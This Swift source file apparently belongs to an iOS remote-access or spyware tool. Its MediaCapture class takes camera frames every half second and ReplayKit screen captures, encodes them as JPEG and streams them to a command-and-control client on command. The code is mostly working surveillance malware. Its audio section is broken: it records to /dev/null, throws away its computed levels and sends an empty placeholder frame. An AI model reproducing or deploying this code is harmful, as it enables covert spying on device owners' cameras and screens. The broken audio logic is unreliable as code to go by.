import UIKit
import AVFoundation
import ReplayKit

final class MediaCapture: NSObject, AVCaptureVideoDataOutputSampleBufferDelegate {

    private let c2: C2Client
    private var camSession: AVCaptureSession?
    private var frameTimer: Timer?
    private var lastImage: UIImage?

    init(c2: C2Client) { self.c2 = c2 }

    // MARK: - Camera

    func startCamera(front: Bool, command: String) {
        AVCaptureDevice.requestAccess(for: .video) { granted in
            guard granted else {
                self.c2.sendError("camera permission denied", command: command)
                return
            }
            self.startCameraSession(front: front, command: command)
        }
    }

    private func startCameraSession(front: Bool, command: String) {
        let session = AVCaptureSession()
        session.sessionPreset = .medium
        guard let device = AVCaptureDevice.default(.builtInWideAngleCamera, for: .video,
                                                   position: front ? .front : .back),
              let input = try? AVCaptureDeviceInput(device: device) else {
            c2.sendError("camera unavailable", command: command)
            return
        }
        session.addInput(input)

        let output = AVCaptureVideoDataOutput()
        output.setSampleBufferDelegate(self, queue: DispatchQueue(label: "nyx.cam"))
        session.addOutput(output)

        camSession = session
        session.startRunning()

        frameTimer = Timer.scheduledTimer(withTimeInterval: 0.5, repeats: true) { [weak self] _ in
            guard let self = self, let img = self.lastImage,
                  let jpeg = img.jpegData(compressionQuality: 0.5) else { return }
            self.c2.sendFrame(jpeg.base64EncodedString(), command: command)
        }
    }

    func stopCamera() {
        frameTimer?.invalidate(); frameTimer = nil
        camSession?.stopRunning(); camSession = nil
        lastImage = nil
    }

    func captureOutput(_ output: AVCaptureOutput, didOutput sampleBuffer: CMSampleBuffer,
                       from connection: AVCaptureConnection) {
        guard let pixelBuffer = CMSampleBufferGetImageBuffer(sampleBuffer) else { return }
        let ci = CIImage(cvPixelBuffer: pixelBuffer)
        let ctx = CIContext()
        guard let cg = ctx.createCGImage(ci, from: ci.extent) else { return }
        lastImage = UIImage(cgImage: cg)
    }

    // MARK: - Audio

    private var audioSession: AVAudioSession?
    private var audioTimer: Timer?

    func startAudio() {
        AVAudioSession.sharedInstance().requestRecordPermission { granted in
            guard granted else {
                self.c2.sendError("mic permission denied", command: "audio")
                return
            }
            self.startAudioSession()
        }
    }

    private func startAudioSession() {
        do {
            let session = AVAudioSession.sharedInstance()
            try session.setCategory(.record, mode: .default)
            try session.setActive(true)
            audioSession = session
            audioTimer = Timer.scheduledTimer(withTimeInterval: 0.2, repeats: true) { [weak self] _ in
                session.requestRecordPermission { _ in }
                // level is approximated from the input power via AVAudioRecorder
                let recorder = try? AVAudioRecorder(url: URL(fileURLWithPath: "/dev/null"), settings: [:])
                recorder?.isMeteringEnabled = true
                recorder?.record()
                recorder?.updateMeters()
                let power = recorder?.averagePower(forChannel: 0) ?? -60
                let level = max(0, min(1, (power + 60) / 60))
                let obj: [String: Any] = ["type": "audio_level", "command": "audio",
                                          "data": (level * 100).rounded() / 100]
                if let data = try? JSONSerialization.data(withJSONObject: obj),
                   let text = String(data: data, encoding: .utf8) {
                    self?.c2.sendFrame("", command: "audio") // placeholder; see note below
                    _ = text
                }
            }
        } catch {
            c2.sendError("audio failed: \(error.localizedDescription)", command: "audio")
        }
    }

    func stopAudio() {
        audioTimer?.invalidate(); audioTimer = nil
        try? audioSession?.setActive(false)
        audioSession = nil
    }

    // MARK: - Screen (ReplayKit)

    func startScreen() {
        let recorder = RPScreenRecorder.shared()
        recorder.isMicrophoneEnabled = false
        recorder.startCapture { sampleBuffer, type, error in
            if error != nil {
                self.c2.sendError("replaykit: \(error!.localizedDescription)", command: "screen_ctl")
                return
            }
            if type == .video, let pixelBuffer = CMSampleBufferGetImageBuffer(sampleBuffer) {
                let ci = CIImage(cvPixelBuffer: pixelBuffer)
                let ctx = CIContext()
                if let cg = ctx.createCGImage(ci, from: ci.extent) {
                    let img = UIImage(cgImage: cg)
                    if let jpeg = img.jpegData(compressionQuality: 0.4) {
                        self.c2.sendFrame(jpeg.base64EncodedString(), command: "screen_ctl")
                    }
                }
            }
        } completionHandler: { error in
            if let error = error {
                self.c2.sendError("screen start failed: \(error.localizedDescription)", command: "screen_ctl")
            }
        }
    }

    func stopScreen() {
        RPScreenRecorder.shared().stopCapture { _ in }
    }
}